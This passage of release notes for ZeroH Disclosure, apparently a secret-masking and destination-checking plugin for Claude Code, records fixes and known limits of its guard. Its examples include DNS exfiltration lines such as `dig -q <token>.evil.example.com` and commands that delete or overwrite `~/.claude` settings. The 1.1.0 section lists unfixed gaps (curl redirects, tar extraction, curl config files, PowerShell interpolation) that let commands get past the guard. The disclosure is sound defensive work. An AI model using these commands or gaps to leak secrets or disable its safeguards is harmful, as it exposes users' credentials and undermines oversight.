ZeroH 1.1.0 keeps the destination checks from 1.0.5: 112 safe-command stops and 8 missed protections. Fixes are planned for 1.1.1 (task 44.9).

The following are inherited limitations, accepted for 1.1.0 by owner ruling 1 on 2026-10-05 for the 112 safe-command stops and 8 missed protections. The 16 missing warnings are separately triaged below. An allow rule permits that value to reach the named host in later calls too: use the stop's actual name/token and only a destination you intend to trust. All names and domains in this table are examples, not real credentials.

| Safe-command kind (112 measured cases, including quoting variants) | Why it can stop                                                                                           | Allow command for the example; replace `NAME` and the host with the ones shown by your stop                                                                                                                                                                                                     |
| ------------------------------------------------------------------ | --------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| SSH `-o SendEnv=…` and `-oSendEnv=…` (44)                          | A variable name is treated as data sent to the SSH host.                                                  | `/zeroh-disclosure:allow NAME host.example.com`                                                                                                                                                                                                                                                 |
| OpenSSL `s_client -pass pass:… -connect …` (23)                    | A password used to unlock a local key is treated as sent to the TLS host.                                 | `/zeroh-disclosure:allow NAME smtp.example.com`                                                                                                                                                                                                                                                 |
| `dig -y` TSIG signing keys (6)                                     | A local signing key is mistaken for a destination; the DNS server and query name can also be stopped.     | `/zeroh-disclosure:allow NAME 203.0.113.1` and `/zeroh-disclosure:allow NAME example.com` allow the real destinations, but **cannot clear the invented key-shaped host**: `/allow` rejects it. Use `dig -k <local-key-file>` instead; there is no valid allow command for that last false stop. |
| `nslookup -srchlist=…` (5)                                         | The search-list value is checked even where the installed client rejects that option.                     | **No valid allow command:** the stopped host contains the secret itself, which `/allow` rejects (and must not store). Leave the secret out of DNS names; most `nslookup` builds reject `-srchlist` anyway.                                                                                      |
| `resolvectl query --search=yes …` (5)                              | The supplied query name is treated as a destination before search behavior is understood.                 | **No valid allow command:** the stopped host contains the secret itself, which `/allow` rejects. Do not put a secret in a DNS query name.                                                                                                                                                       |
| PowerShell Git `-chttp.extraheader=…` (6)                          | PowerShell splits a dotted attached option; ZeroH stops it before Git can reject the malformed arguments. | `/zeroh-disclosure:allow NAME git.example.com` gets past ZeroH; Git can still reject the command.                                                                                                                                                                                               |
| Curl with a token only in a shell comment (3)                      | Comment text is treated as data sent to the URL.                                                          | `/zeroh-disclosure:allow NAME api.example.com` (or `a.example.com` in the joined-option example)                                                                                                                                                                                                |
| Curl abbreviated `--data-b` (20)                                   | The allowed target is combined with an invented target from the value.                                    | **No valid allow command** for the invented target (it is the secret itself). Write the option in full, `--data-binary`, which ZeroH reads correctly.                                                                                                                                           |

The 8 missed protections are curl redirects to another host (5 shell cases: the second host is not checked or warned about), extraction by `tar -xf … -C .claude/` into protected settings (2 Bash/zsh cases), and the recorded MySQL `-pPASSWORD` command (1 case: its database host is missed). These can run without the expected protection or notice. Check redirects and database targets yourself, and do not let archive extraction replace Claude Code or ZeroH settings. Task 44.9 in 1.1.1 covers all three kinds.

The destination gate also records this limitations notice (the notice is in these notes, not emitted by every command):

ZeroH Disclosure 1.1.0 uses the shipped 1.0 destination analyzer. Known limitations: 112 false stops, 8 missed protections and 16 notice gaps. Review sensitive destinations before running commands. Fixes are scheduled for 1.1.1, task 44.9.

**The 16 missing warnings.** Each named case below is deferred under the release rule because it adds no new false stop, broken command or regression; it is a pre-existing check that runs without the expected warning. These release-note notices are the disclosure for 1.1.0, not a claim that the command now prints them. The unchanged baseline records ruling 1 as provenance; that ruling did not cover these 16 warnings. Each case is assigned to 1.1.1 task 44.9, which inventories its case id.

- 43-bash-FINDINGS3: Bash: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.1 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.1, task 44.9.

- 43-bash-curl-default-config: Bash: curl reads its default configuration. Deferral reason: an existing missing default-configuration warning, with no new stop or command change; the replacement will inspect configuration effects. Notice: Curl can load a default configuration even without -K; ZeroH 1.1.0 does not inspect it or warn about its destinations. Review it yourself before sending a secret. Next release: 1.1.1, task 44.9.

- 43-zsh-FINDINGS3: zsh: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.1 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.1, task 44.9.

- 43-zsh-curl-default-config: zsh: curl reads its default configuration. Deferral reason: an existing missing default-configuration warning, with no new stop or command change; the replacement will inspect configuration effects. Notice: Curl can load a default configuration even without -K; ZeroH 1.1.0 does not inspect it or warn about its destinations. Review it yourself before sending a secret. Next release: 1.1.1, task 44.9.

- 43-pwsh-FINDINGS3: PowerShell 7: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.1 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.1, task 44.9.

- 43-pwsh-curl-default-config: PowerShell 7: curl reads its default configuration. Deferral reason: an existing missing default-configuration warning, with no new stop or command change; the replacement will inspect configuration effects. Notice: Curl can load a default configuration even without -K; ZeroH 1.1.0 does not inspect it or warn about its destinations. Review it yourself before sending a secret. Next release: 1.1.1, task 44.9.

- 43-powershell-FINDINGS3: Windows PowerShell 5.1: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.1 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.1, task 44.9.

- 43-powershell-curl-default-config: Windows PowerShell 5.1: curl reads its default configuration. Deferral reason: an existing missing default-configuration warning, with no new stop or command change; the replacement will inspect configuration effects. Notice: Curl can load a default configuration even without -K; ZeroH 1.1.0 does not inspect it or warn about its destinations. Review it yourself before sending a secret. Next release: 1.1.1, task 44.9.

- 43-cmd-FINDINGS3: cmd: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.1 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.1, task 44.9.

- 43-cmd-curl-default-config: cmd: curl reads its default configuration. Deferral reason: an existing missing default-configuration warning, with no new stop or command change; the replacement will inspect configuration effects. Notice: Curl can load a default configuration even without -K; ZeroH 1.1.0 does not inspect it or warn about its destinations. Review it yourself before sending a secret. Next release: 1.1.1, task 44.9.

- 43-pwsh-reference-suffix: PowerShell 7: $STRIPE_KEY_SUFFIX is a different variable from $STRIPE_KEY. Deferral reason: an existing missed variable warning, with no new stop or command change; correct variable boundaries need the 1.1.1 parser. Notice: A secret loaded inside a PowerShell command through a suffixed variable may go unchecked without a warning. ZeroH 1.1.0 does not reliably track that variable; review its destination yourself. Next release: 1.1.1, task 44.9.

- 43-pwsh-reference-boundary: PowerShell 7: ${STRIPE_KEY}_SUFFIX builds a value at run time. Deferral reason: an existing missed interpolation warning, with no new stop or command change; interpolation handling belongs in the 1.1.1 parser. Notice: A secret joined to other text inside a PowerShell command may go unchecked without a warning. ZeroH 1.1.0 does not reliably track the joined value; review its destination yourself. Next release: 1.1.1, task 44.9.

- 43-powershell-reference-suffix: Windows PowerShell 5.1: $STRIPE_KEY_SUFFIX is a different variable from $STRIPE_KEY. Deferral reason: an existing missed variable warning, with no new stop or command change; correct variable boundaries need the 1.1.1 parser. Notice: A secret loaded inside a PowerShell command through a suffixed variable may go unchecked without a warning. ZeroH 1.1.0 does not reliably track that variable; review its destination yourself. Next release: 1.1.1, task 44.9.

- 43-powershell-reference-boundary: Windows PowerShell 5.1: ${STRIPE_KEY}_SUFFIX builds a value at run time. Deferral reason: an existing missed interpolation warning, with no new stop or command change; interpolation handling belongs in the 1.1.1 parser. Notice: A secret joined to other text inside a PowerShell command may go unchecked without a warning. ZeroH 1.1.0 does not reliably track the joined value; review its destination yourself. Next release: 1.1.1, task 44.9.

- 43-spike-03: Bash: curl -K reads a configuration file. Deferral reason: an existing missing configuration-file warning, with no new stop or command change; keep the shipped analyzer until the 1.1.1 replacement. Notice: Curl configuration files can change where data goes; ZeroH 1.1.0 does not inspect them or show a per-command warning. Review the file and its destinations yourself. Next release: 1.1.1, task 44.9.

- 43-spike-33: Bash: a heredoc inside command substitution builds the curl payload. Deferral reason: an existing missing dynamic-value warning in a recorded analysis seed, with no new stop or command change; the 1.1.1 parser must track the construct. Notice: A value built by a heredoc inside command substitution may be sent without ZeroH checking it or showing a warning. Review that command and destination yourself. Next release: 1.1.1, task 44.9.

- **Windows folder permissions (ruling 10, 2026-10-06):** one bounded best-effort permission attempt. If it fails or times out, private writes and protection continue as in 1.0, with `storage folder permissions not confirmed`; no content refusal is added. This is not a guarantee that other programs running as you cannot read the folder. The owner plans to put it outside the model sandbox.
- **Node 26 on Windows (ruling 11, 2026-10-06):** the WIN11 probe (run 37506456677) observed 14 abnormal exits in 6,000 hook calls, about 0.2%, including a V8 failure. Such an event has no check, masking or notice, and block mode cannot apply. **Use Node 22 LTS on Windows.** See [Windows limitations](docs/windows-storage.md#known-limitation-node-26-on-windows).
- **Four block-mode exceptions:** when the uncertain mode itself cannot be read (a broken install, or an unreadable user `config.env`), hooks answer as in pass mode; images and scanned PDFs pass unmasked with an unknown-format notice; a proxy request whose vault cannot be saved sends new values unmasked and reports them at Stop (already saved values stay masked); Node older than 20 steps aside in both modes and warns once at SessionStart. Block mode does not make these checks available.
- **Commands without secrets or protected paths:** an unparseable command runs unchecked without a notice in both modes. Parsing notices are not a promise to parse every command.
- **Unreadable project settings:** PreToolUse can refuse in block mode when the user's own settings establish that mode; prompt and output hooks continue with defaults. A block setting only in an unreadable project file cannot take effect.
- **Receipts stay local files.** The receipt core relay is not built. Miss reports also stay on this computer; no Blade Labs intake service is built.
- **Typed-value suggestion:** the notice path is built, but whether the user sees the suggestion on a live screen is not checked yet.
- **One shared token format:** recognising gateway tokens does not make them restorable by Disclosure. A common format and cross-restore wait for the gateway owners in 1.1.x (phase 58).
- **Documentation-looking passwords (ruling 9, 2026-10-06):** the inherited exemptions apply only to URL passwords and wholly unquoted `-u user:<placeholder>` credentials. A real password shaped like a documentation placeholder can be missed there; elsewhere it is masked.
- **Live evidence:** the real compaction transcript, macOS/Windows owner checks and desktop label remain pending. Local tests and routing captures do not replace the complete live release matrix.

### Dots

Headless Dots get the plugin's file/output protection, gateway-token recognition and local signed receipts. **Typed prompts stay unmasked while AF2 puts `ANTHROPIC_BASE_URL` in the process environment.** AF2 ticket **M2.2** must move the gateway URL into user `settings.json` `env`, preserving ZeroH's routing and status-line keys.

The **receipt core relay is not built**; receipts stay local. A future relay must hand the unchanged receipt to the AF2 core for wrapping and signing.

Both routing checks were **verified on 2026-10-05**, recorded in the 1.1 arc by commit **a7ce0fd52**, with real Claude Code **2.1.282**, isolated homes, fake values and a local capture server:

- A plain-HTTP loopback upstream on a different port was accepted without triggering `isProxyLoop`. The proxy probed it, forwarded requests, and the fake typed token arrived masked, including on the first run.
- `claude -p --input-format stream-json` sent `x-claude-code-session-id`, matching its session id; `--resume` kept the resumed id. The header also reached the fake gateway through the proxy.

These checks did not exercise a real AF2 Docker box, its egress proxy or credential insertion, macOS/Windows, or an answering model.

## 1.0.5

Features: ~statusline, ~uninstall.clean (see [docs/features.md](docs/features.md))

- **Long-running sessions now ask for a restart when they predate ZeroH.** A session started before ZeroH was installed or updated could say `🔴 hooks never ran` and send you to doctor even though nothing was broken. It now says `🟡 started before ZeroH` and asks you to restart Claude Code so the session can be protected.
- **Uninstall keeps a marketplace entry it can't prove ZeroH created.** On installs upgraded from 1.0.2 or 1.0.3, the first-run record does not say whether ZeroH created the `zeroh` marketplace entry or added auto-update to yours. Uninstall now removes only `autoUpdate` from such an entry; 1.0.4 deleted the whole entry, including one you had added yourself.
- **A cancelled or refused uninstall no longer says "local cleanup failed".** Nothing was attempted, so no cleanup outcome is printed.

## 1.0.4

Features: ~doctor, ~uninstall.clean, ~proxy.lifecycle (see [docs/features.md](docs/features.md))

- **An ANTHROPIC_BASE_URL set outside ZeroH is named, not called "proxy not running".** A variable in your shell, a Windows environment variable or a project settings file keeps Claude Code off the local proxy, so typed prompts go as typed. The line under such a prompt now says so and how to remove it, and doctor says where it is set (a settings file, or the environment Claude Code started in) and that `--fix` can't change it. It used to send you to doctor, which found nothing about it.
- **Doctor stays clear on a healthy install.** The running proxy's `daemon.pid` is now recognized as a current file; an unknown file in the proxy folder is still reported.
- **Uninstall removes marketplace auto-update only where ZeroH added it.** If your marketplace entry was already there, its source stays; an entry you changed later stays untouched.
- **Typed uninstall continues after the hook returns.** Removal runs in the background with a private log. If the log is gone, every removal step finished. If it remains, follow the remaining steps at its end. Check `claude plugin list` to confirm that Claude Code no longer lists ZeroH Disclosure.
- **Proxy startup leaves time for SessionStart repair.** SessionStart shares one deadline of at most eight seconds between the proxy lock wait and daemon startup, then removes a dead proxy setting if startup fails. The terminal CLI can still wait up to 20 seconds.

## 1.0.3

Features: ~statusline (see [docs/features.md](docs/features.md))

- **An idle session no longer shows 🔴 hooks stopped.** The status line compared the time the
  transcript file last changed with the last hook run, and Claude Code keeps writing to the
  transcript while a session sits idle (titles, file-history snapshots, summaries, attachments)
  with no hook to run. After 30 seconds of that, the line said `🔴 hooks stopped` until you typed
  something. Now it reads only the end of the transcript and compares the time of your latest
  prompt or tool result, the entries that always run ZeroH's hooks, with the last hook run.
  Hooks that really stopped (the plugin disabled or its hooks removed mid-session) still turn it
  red at the next prompt or tool call. A 50 MB transcript costs the same few milliseconds as a
  short one.

- **Hex keys named as secrets are masked again.** A 40-, 64- or 128-character hex value or a UUID
  was never masked, even after a key name, an `Authorization` header, a URL password or
  `Password=` (for example `SECRET_KEY=<openssl rand -hex 32>`), because the detector treated every
  digest-shaped value as a hash. Now only a value with nothing marking it as a secret is treated
  that way: bare git SHAs, checksums and UUIDs in logs stay unmasked.
- **Large tool output is scanned in linear time.** Two helpers took time that grew with the
  square of the input (one long JSON line of numbers, a wide CSV table, tens of thousands of
  findings): a 20,000-row table took up to 113 s and now takes about half a second.

## 1.0.2

Features: ~uninstall.clean, ~doctor, ~proxy.lifecycle (see [docs/features.md](docs/features.md))

- **Receipts ZeroH Disclosure 0.1 kept in your projects are never deleted.** 0.1 wrote each
  session's signed receipts, ProofPacks and keys to `<project>/.zeroh/sessions/<session>/`.
  1.0.1's `doctor --fix` and `uninstall` deleted those folders as "left by an earlier test build".
  Now `doctor --fix` never touches them (it removes only an empty one, and names the others).
  `uninstall` copies their public part (the signed receipts without the typed text of an
  unfinished turn, ProofPacks, evidence events and the public key) to
  `<receipts folder>/legacy/`, and never copies a private key, the session key or a typed value.
  A folder that still holds one of those stays where it is; uninstall says where it is and gives
  the command that deletes it. `--delete-receipts` doesn't delete them either.
- **Uninstall removes the plugin last.** It loads everything it needs first, then takes out the
  proxy, its settings entry, the status line and ZeroH's folder, keeps the receipts, and only
  then runs `claude plugin uninstall`, so Claude Code deleting the plugin's folder can't stop the
  cleanup halfway.
- **A plugin update no longer refuses the requests of other open sessions.** The proxy is shared
  by every Claude Code session. When one session started a newer version, the old proxy stopped
  before the new one had loaded, and requests other sessions sent in that time failed with
  "connection refused" (a subagent died in dogfooding). Now the new proxy loads first and then
  takes the port over from the old one within milliseconds. The old one finishes its open
  requests and still serves requests already on its open connections. A connection attempt in
  those milliseconds is refused once, and Claude Code's retry succeeds. A handover with no gap at
  all (passing the listening port itself) is planned for 1.1.

## 1.0.1

- The settings guard no longer refuses paths that merely start with ZeroH's folder name (`~/.zeroh-backup`, `<home>-something`): a path counts as ZeroH's only when it is the folder or inside it.

Features: +guard.session-files, ~statusline, ~report-miss, ~report-miss.on-request,
~receipt.stop-line, ~allow.user-command, ~unmask.end-status, ~mask.tool-output,
~pass.uncertain-notice, ~display.real-values (see [docs/features.md](docs/features.md))

### Fixes from live use of 1.0.0

- **Add ZeroH to your own status line in one step.** When you already have a status line,
  `/zeroh-disclosure:settings statusline on` now adds ZeroH's part on its own line under yours
  instead of printing a long command to paste. Claude Code cuts a long line short with "…", so a
  part added at the end could not be seen; the style key `"position": "end"` puts it after your
  last line instead (`<your line> · 🛡️ ZeroH · 🟢 protected · …`). Your
  script is not changed: ZeroH runs your command with the same input, then shows its part; if your
  command fails, prints nothing or runs past 2 seconds (ZeroH then stops it and what it started),
  ZeroH's part shows alone. On Windows ZeroH doesn't add its part to your line yet (1.1); it
  leaves your status line as it is and points to docs/statusline.md. `statusline off` and uninstall put
  your status line back exactly. Claude can't do this for you; it is told to ask you to type the
  command. To compose it by hand, `docs/statusline.md` has the command, and Claude can read it
  from the about skill (`zeroh-disclosure statusline segment-command`) instead of searching the
  plugin's files.
- **The Stop line says what Claude got in plain words.** Up to three tokens (keys and passwords
  first), then the rest counted by kind and where they came from ("in your message", "in
  signup-errors.log", "in command output", "in <tool> output", "for STRIPE_KEY") instead of "⟦…⟧
  for typed". Personal data shows a short preview (`a…@domain`); a key, password or other secret
  shows no part of its start, only its last four characters when it is 24 characters or longer,
  because Claude Code keeps the line in the session transcript. `/zeroh-disclosure:mask-show` and receipt.html use the same
  plain-English sources.
- **Values shown under an unmask are counted once per tool call.** Three addresses read under a
  grant were counted as 6 on the Stop line and in the status line's `sent` count. Reading the same
  values again in a later tool call still counts them again.
- **Reporting a missed value no longer interrupts you.** When Claude spots an unmasked value
  itself, ZeroH masks it, keeps a local note and says so in one line, with no dialog.
  `/zeroh-disclosure:report-miss` is one private form: Submit masks the value and keeps a
  shape-only note, Cancel changes nothing. `/zeroh-disclosure:report-miss list` and
  `delete <id>` show and remove the notes; only you can delete. Reports stay on this computer; the
  dialog no longer promises sending in 1.1.
- **The briefing no longer says your transcript keeps only tokens.** Claude Code's own session
  file keeps what you type as you typed it (the proxy masks it on the way to the model), values
  shown under an unmask, and the real values ZeroH puts back into Edit, Write and MCP inputs; other
  tool output and file reads are saved with tokens. A command that copies, uploads or prints Claude
  Code's session files now runs with a notice, and `/zeroh-disclosure:settings uncertain block`
  stops it.
- **Claude writes the token in commands instead of reading secrets from environment variables**,
  so ZeroH checks the host. When a command still uses a variable ZeroH knows, the notice names it
  ("ZeroH couldn't check where $STRIPE_KEY went (it was loaded inside the command or the
  shell)…") and ends with "Type
  /zeroh-disclosure:settings uncertain block to stop these instead."
- **Claude no longer stalls before a host a value may not reach.** It is told that for a host
  ZeroH can read, ZeroH stops such a command before anything is sent, so it need not ask first for
  that reason. Where ZeroH can't tell the destination (a script, a variable host, git push), the
  real value is put back and the command runs with a notice, so Claude still asks you before
  sending a secret somewhere you didn't ask for.
- **When an unmask ends, Claude no longer takes back what it said.** `end_unmask` and the next
  prompt tell Claude that the values it saw during the grant now appear as tokens in its history,
  and that what it said about them was based on the real values.
- **`find … -exec … \;` works again.** ZeroH's exit-status wrapper put its `|| echo` between the
  `\` and the `;`, so find failed with "Expected '... ;'".
- **Allow a value you typed.** `/zeroh-disclosure:allow ⟦API_KEY-384bb5⟧ <host>` (or
  `[API_KEY-…]`, or `--remove`) targets the key you typed, the one a stop names. A raw value is
  stored as its token and one ZeroH doesn't know is refused, so the allow list never holds a
  secret. `/zeroh-disclosure:allow` lists typed keys by token, and "allowed:" now says "Ask Claude
  to try again."
- **Claude Code's own variables are not offered for allowing.** `CLAUDE_CODE_MESSAGING_TOKEN` and
  other `CLAUDE_CODE_*` values stay masked, but no longer appear in the allow list or the
  known-secrets count.

## 1.0.0

Features: +install.auto-update, +install.first-run, +runtime.node, +hooks.watchdog,
+proxy.lifecycle, +proxy.upstream, +mask.prompt-hook, +mask.background-output, +mask.documents,
+mask.write-input, +token.format, +restore.bash, +restore.powershell, +restore.file-tools,
+restore.mcp-server, +restore.scope, +restore.uncertain-destination, +pass.ran-with-token,
+allow.builtin-hosts, +guard.file-tools, +guard.shell, +guard.host-cli, +detect.secrets-context,
+detect.known-values, +detect.typed-random, +unmask.command, +unmask.end-status,
+receipt.stop-line, +receipt.retention, +receipt.slip-command, +report-miss.on-request,
+statusline.style, +statusline.json, +cmd.status, +mgmt.fix-commands, +settings.show,
+settings.user-config, +settings.repo-tighten-only, +proxy.toggle, +doctor, +vault.encrypted,
+platform.macos, +platform.linux, +platform.windows, +shell.powershell, ~install.plugin,
~mask.prompt, ~mask.context, ~mask.tool-output, ~mask.file-read, ~display.real-values,
~stop.disallowed-host, ~allow.user-command, ~pass.uncertain-notice, ~settings.uncertain-block,
~detect.keys-gitleaks, ~detect.pii-33, ~unmask.dialog, ~receipt.signed, ~report.local,
~report-miss, ~banner.session-start, ~statusline, ~mgmt.user-authority, ~vault.retention,
~uninstall.clean, -restore.allowed-host, -statusline.custom, -guard.settings, -proxy.manage (see
[docs/features.md](docs/features.md))

### Fixes from live use of 1.0.0-rc.1 and rc.2

- **A value from your context is put back in a local command.** An email Claude Code loads from
  `CLAUDE.md` reaches the model as a token. When Claude set it as the git author
  (`git -c user.email=<token> commit`), the commit was made with the token text. Two causes, both
  fixed: the proxy also masked sessions ZeroH's hooks don't run in (a session with the plugin
  disabled, or one Claude Code starts without plugins), where nothing can put a token back; those
  sessions now pass through unmasked, as without ZeroH. And in a session with the hooks, the
  address's own domain was read as a destination, so the restore was stopped; an email address
  used as data is no longer a destination (`ssh user@host` still names one).
- **An `az` command to your own server is no longer stopped twice.** Claude created an Azure Bot
  whose endpoint was `https://pm.<IP>.sslip.io/…` with `--query sku.name`, after ZeroH had masked
  the server's IP. The command was stopped as the IP leaving for `pm.<IP>.sslip.io` and for
  `sku.name`. Both fixed: an IP address put back into a host that is that address or is built
  from it (`sslip.io`, `nip.io`, `https://<IP>:8443`, `ssh root@<IP>`) is where the call goes,
  not data sent there; and a bare dotted word (`sku.name`, `compute.zone`, `image.tag=…`,
  `app.kubernetes.io/name`, `-o jsonpath={.status}`, `config.yaml`) or address is a destination
  only as a network command's operand, in a URL, as `user@host` or as `host:port`, no longer
  because its last label happens to be a TLD. A command ZeroH can't read (`az`, `aws`, `gcloud`,
  `kubectl`, `terraform`, `docker`) is an uncertain destination as before: it runs with a notice,
  and `block` mode denies it. A key put back towards a URL or network operand that isn't allowed
  for it is still stopped, and so is an IP sent to any other host.
- **The receipt says when a value went out in plain text.** `raw_content_sent_to_ai_provider` was
  always `false`, even for a prompt sent as typed while the proxy wasn't running. It is now `true`
  for such a prompt, and the signed turn summary says the same for the whole turn (values shown
  under an unmask grant included) as `values_sent_to_ai_provider`, a name of its own so the two
  scopes can't be confused. Earlier receipts still verify.
- **A plain word is masked where it appears as a password, no longer everywhere.** A lowercase
  word typed after `password=` was masked as a PASSWORD, and then everywhere that word appeared,
  in every later file and command output. It is still masked where it follows `password=` (the
  same text is a real password in a shell export, a connection string or a sentence that tells
  one; `/zeroh-disclosure:unmask` shows it), but a plain word ZeroH found by the name before it,
  typed or in output, is no longer matched anywhere else. Such words kept from earlier versions
  stop spreading too. Your `.env` and credential-file values and values you report still match
  everywhere.
- **GitHub App tokens in their new format are masked whole.** GitHub App installation tokens,
  including the Actions `GITHUB_TOKEN`, now come as `ghs_<app id>_<JWT>` (about 520 characters,
  two dots; [GitHub changelog](https://github.blog/changelog/2026-05-15-github-app-installation-tokens-per-request-override-header/)).
  The gitleaks rules match only the old 40-character form, so such a token in a prompt, a file or
  command output was not found. A local rule in the detection engine now finds it and masks all of
  it; the old form is still found. GitHub announced no new format for its other token types.

### Fixes from the architecture review

- **No dead tokens when the vault can't be saved.** A vault that opens but can't be saved (another
  writer holds its lock, a disk error) made ZeroH send new values as tokens nothing could put back.
  Every mask path (the proxy, tool output, a raw secret written into a file) now keeps masked only
  the values already on disk and passes new ones unmasked, with the line "not protected (ZeroH
  couldn't save its vault) · /zeroh-disclosure:doctor", counted under a new reason,
  `vault-unsaveable`. The proxy can't show a line itself, so the turn's Stop line says it. With
  `uncertain block` the output is withheld or the call stopped instead.
- **A proxy without a login item no longer strands a session.** Where the system refuses the login
  item, the proxy leaves once no ZeroH session is live. It closed its port, so a session still
  using it (the plugin disabled in that project, or a session Claude Code started without plugins)
  failed with "Connection refused". It now takes its settings entries out as before and then keeps
  serving that session, unmasked, until it has been idle for 12 hours; the next ZeroH session
  replaces it.
- **After uninstall the proxy masks nothing.** The retired proxy kept replacing values it knew with
  tokens after uninstall, though the vault and hooks that put tokens back were gone, so commands and
  the screen got dead tokens. It now passes everything through until the session ends. After
  `proxy off` and `doctor --fix` it still masks the values it masked before (the vault and hooks
  remain), and a session it never masked passes through, as before it retired.
- **Claude Code's settings are protected however git or an archiver is called.** The guard read
  program options with checks of its own, apart from the destination check, and they had drifted:
  `git -C /tmp rm ~/.claude/settings.json` was read as the subcommand `/tmp` and passed, as did
  `tar --to-command=sh`, `sort --compress-program=sh`, `zip -TT` and `sort -o` against a settings
  file, while `rg -e --pre` (searching for the text `--pre`) was stopped. The guard now uses the same
  readers as the destination check, so these are stopped (or read) the same way everywhere.
- **The turn summary's format is frozen.** `zeroh-turn-summary/v1` verifies only with exactly the
  fields 1.0.0 signs; a new field will be a `v2` schema. A development build's summary without
  `values_sent_to_ai_provider` no longer verifies (no release signed one). Receipts from release
  candidates, which have no summary, still verify as covering the typed prompt only.
- **What ZeroH says matches what it does.** `/zeroh-disclosure:status` said a secret in the prompt
  that puts a session behind the proxy "is stopped, not sent"; by default it is sent with a "not
  protected" line (stopped with `uncertain block`), and the line now says whichever applies. The
  full banner of a session whose proxy is down said both that a secret is sent with a notice and
  that it is stopped; no prompt is sent until the proxy is back, and it now says only that. The
  unused "no login item, what you type can't be masked" state is gone (without a login item the
  proxy runs for the session and masks typing). The how-to and troubleshooting pages no longer
  say that requests the proxy can't tie to a ZeroH session are masked: they pass through unmasked.

### Fixes from the pre-1.0.0 review

- **Unpacking an archive into Claude Code's settings is stopped.** `tar -xf a.tar -C ~/.claude
settings.json` replaced `settings.json` with no stop and no line. The command reader now resolves
  the files `tar`, `unzip -d` and `7z x -o` extract against their folder, so a named protected file
  is the default stop; unpacking files ZeroH can't name into a protected folder runs with the "not
  protected" line (`uncertain block` stops it).
- **A retired proxy masks each session with its own project's values.** After `proxy off` or
  `doctor --fix` the retired proxy used one catalog of every project's values for every session,
  so a value known only in one project reached another project's session as a token nothing there
  could put back.
- **A prompt sent as typed because the vault couldn't be saved says so.** The proxy then masks only
  the values already in the vault, but the receipt, the Stop line ("1 value masked", "Claude saw
  ⟦…⟧") and the signed turn summary said the new values were masked. They now count them as sent
  (`values_sent`, `values_sent_to_ai_provider`, `raw_content_sent_to_ai_provider`), and the
  "not protected" record of the prompt is kept. With `uncertain block` the proxy also passes such
  values, by design: refusing the request would end the session (see the
  [product principles](docs/product-principles.md)).
- **A value put back into a DNS name is checked.** `dig -q <token>.evil.example.com` ran with the
  real value in both modes: the value of `-q` was read as an option value, not a name. Every
  option of a network program that names a host, a name or a URL is now a destination (`dig -q`
  and `-x`, `curl --dns-servers` and `--ipfs-gateway`, `wget -e http_proxy=`, the proxy options of
  `aria2c`, `httpie` and `ncat`, SOCKS and PROXY addresses in `socat`, `ssh -W`, `-L` and `-R`,
  the ssh inside `rsync -e` and `mosh --ssh`, `git remote add` and `set-url`, `openssl
-servername`, `traceroute -g`, `mtr`, `tracepath`, `Resolve-DnsName -Name/-Server`); what reads
  names from a file (`dig -f`, `drill -f`, `mtr -F`) or runs a program (`socat SYSTEM:`, `scp -S`)
  is uncertain. A name with a token in one of its labels is the destination as a whole, so a value
  that can't be read as a host name stops too, and a deny shows such a name with the token, never
  the value.
- **A value in a name lookup is checked wherever it stands.** `dig +domain=<token>.evil.example
probe` and `nslookup -domain=…` ran with the value in a search domain. For the programs that look
  names up (`dig`, `nslookup`, `host`, `drill`, `delv`, `kdig`, `getent hosts`, `resolvectl`,
  `dscacheutil`, `nmap`, `Resolve-DnsName`) every argument with a value put back in it is now a
  destination, since the name servers receive it; an IP address looked up as itself is its own.
- **Only an IP address's own name is exempt for it.** A restored IP was accepted for any host that
  contained it (`203.0.113.7.evil.example.com`), and then also as data in the same command. The
  exception now covers exactly the address (any port, `[v6]`) and its names on the address-mapping
  services `sslip.io` and `nip.io` (`<ip>.sslip.io`, `<a-b-c-d>.sslip.io`, `pm.<ip>.sslip.io`,
  `pm-<a-b-c-d>.nip.io`, IPv6 as `2001-db8--1.sslip.io`); the address as data to that same host is
  allowed, as data to any other host it is checked.
  A mapping name counts only when the address is the only address-like sequence in it: the
  services pick the first one, so `198.51.100.9.x.<ip>.sslip.io` goes to 198.51.100.9.
- **Text a shell does not expand is never a variable.** After PowerShell's `--%` everything is
  passed as written, so a credential there is a literal: it was taken for a variable and ran with a
  notice. It now stops like any literal when its host isn't allowed. The same holds for single
  quotes, here-strings and backtick escapes in PowerShell and for `$'…'`, backslash escapes and
  quoted here-docs in Bash. Code handed to another shell (`eval`, `bash -c`, `pwsh -Command`, `iex`,
  `cmd /c`, `env -S`) is read twice, so a variable written into it is not proven to be the value;
  where that code is one single-quoted string, the inner shell's own reading decides. Checked
  against real Bash and PowerShell.
- **A variable you typed in the prompt is judged as a variable.** Your prompt's
  `-u "<variable>:"` reached Claude as a token (the detector masks references like any value);
  Claude ran the command with the token, and ZeroH stopped `api.stripe.com` as a secret leaving.
  A value put back that, in the command's shell, is only a variable reference is now judged like
  one Claude wrote: it runs with the "not protected (a variable whose value ZeroH cannot see)" line
  (`uncertain block` stops it). Being a variable's name, not a value, it is put back inline where
  the token stands, so the shell expands your variable as typed (it was sent as its name before):
  only where that occurrence is expanded by the shell, and braced (`${STRIPE_KEY}_SUFFIX`) so the
  name keeps its end. An occurrence the shell reads as text (single quotes, `$'…'`, an escape,
